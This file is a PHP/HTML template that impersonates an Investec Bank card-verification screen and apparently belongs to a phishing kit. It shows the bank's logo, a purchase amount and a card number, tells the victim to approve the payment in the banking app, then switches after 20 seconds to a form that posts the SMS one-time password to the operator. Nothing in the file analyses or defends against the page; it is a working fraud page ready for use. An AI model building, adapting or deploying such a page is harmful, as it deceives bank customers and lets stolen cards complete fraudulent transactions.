<!-- bk/investec.php -->
<!-- INVESTEC BANK LEGACY TEMPLATE -->
<style>
    .dsc-wrapper {
        font-family: Arial, Helvetica, sans-serif;
        color: #585858;
        padding: 20px;
        background: #fff;
        text-align: left;
    }
    .dsc-header-text {
        font-size: 18px;
        color: #999;
        margin-bottom: 15px;
        border-bottom: 1px solid #e0e0e0;
        padding-bottom: 10px;
    }
    .dsc-logos {
        display: flex;
        justify-content: space-between;
        align-items: center;
        margin-bottom: 20px;
        border-bottom: 2px solid #000; /* Discovery Black Line */
        padding-bottom: 10px;
    }
    .dsc-text {
        font-size: 13px;
        line-height: 1.4;
        margin-bottom: 15px;
    }
    .dsc-table {
        width: 100%;
        font-size: 12px;
        font-weight: bold;
        color: #444;
        margin-bottom: 20px;
    }
    .dsc-table td {
        padding: 5px 0;
    }
    .dsc-table td:first-child {
        text-align: right;
        padding-right: 15px;
        color: #666;
        width: 40%;
    }
    .dsc-input {
        border: 1px solid #999;
        padding: 4px;
        width: 150px;
    }
    .dsc-btn {
        background: #000; /* Discovery Black */
        border: 1px solid #000;
        color: #fff;
        font-weight: bold;
        font-size: 12px;
        padding: 6px 15px;
        cursor: pointer;
    }
    .dsc-link {
        color: #003399;
        text-decoration: underline;
        font-size: 12px;
        cursor: pointer;
    }
    .dsc-footer-link {
        font-size: 12px;
        color: #444;
        text-decoration: underline;
        margin-top: 20px;
        display: inline-block;
    }
</style>

<div class="dsc-wrapper">
    
    <div class="dsc-header-text">
        Your bank has requested additional verification.
    </div>

    <div class="dsc-logos">
        <!-- INVESTEC LOGO -->
        <img src="https://upload.wikimedia.org/wikipedia/en/thumb/e/e0/Investec_logo.svg/2560px-Investec_logo.svg.png" height="30" alt="Investec Bank">
        <!-- NETWORK LOGO -->
        <img src="<?= $network_logo ?>" height="40" alt="Network">
    </div>

    <!-- VIEW 1: APP APPROVAL (First 20s) -->
    <div id="dsc-step-1">
        <p class="dsc-text">
            As an additional security measure, you will have to approve this purchase via the <strong>Investec Banking App</strong>.
        </p>
        <p class="dsc-text">
            Tap on the notification sent to your device, or open the App and follow the instructions. You will then return to continue with this transaction.
        </p>
        
        <div style="margin-top: 30px;">
            <p class="dsc-text" style="font-size: 12px; color: #666;">Did you just approve the transaction?</p>
            <a href="#" onclick="forceDscOtp()" class="dsc-link">Click here to continue to the merchant site</a>
        </div>

        <div style="margin-top: 40px; display:flex; justify-content:space-between;">
            <a href="#" class="dsc-footer-link">Help</a>
            <a href="#" class="dsc-footer-link" style="color: #666;">Cancel Transaction</a>
        </div>
    </div>

    <!-- VIEW 2: OTP INPUT (After 20s) -->
    <div id="dsc-step-2" style="display: none;">
        <p class="dsc-text">
            Please enter the OTP sent to you via SMS. Please note that you have a maximum of three attempts.
        </p>

        <h4 style="color: #666; font-size: 14px; margin-bottom: 10px;">Transaction Details</h4>
        <hr style="border: 0; border-top: 1px solid #ccc; margin-bottom: 15px;">

        <form method="POST">
            <table class="dsc-table">
                <tr>
                    <td>Transaction Amount:</td>
                    <td>ZAR <?= $price ?></td>
                </tr>
                <tr>
                    <td>Card Number:</td>
                    <td><?= htmlspecialchars($card_display) ?></td>
                </tr>
                <tr>
                    <td>Enter OTP:</td>
                    <td>
                        <input type="tel" name="otp_code" class="dsc-input" maxlength="8" autocomplete="off" required>
                        <?php if($otp_error): ?>
                            <div style="color: red; font-weight: normal; margin-top: 5px;"><?= $otp_error ?></div>
                        <?php endif; ?>
                    </td>
                </tr>
            </table>

            <div style="display: flex; justify-content: space-between; align-items: center; margin-top: 20px;">
                <a href="#" class="dsc-link">Send Another OTP</a>
                <button type="submit" class="dsc-btn">Submit</button>
            </div>
        </form>

        <div style="margin-top: 30px; display:flex; justify-content:space-between;">
            <a href="#" class="dsc-footer-link">Help</a>
            <a href="#" class="dsc-footer-link" style="float: right; color: #666;">Exit</a>
        </div>
    </div>

</div>

<script>
    // LOGIC: Dwez mn Step 1 l Step 2 auto
    function forceDscOtp() {
        document.getElementById('dsc-step-1').style.display = 'none';
        document.getElementById('dsc-step-2').style.display = 'block';
    }

    // Auto-switch after 20 seconds
    setTimeout(forceDscOtp, 20000);

    // Ila deja kan error, affichi Step 2 direct
    <?php if($otp_error): ?>
        forceDscOtp();
    <?php endif; ?>
</script>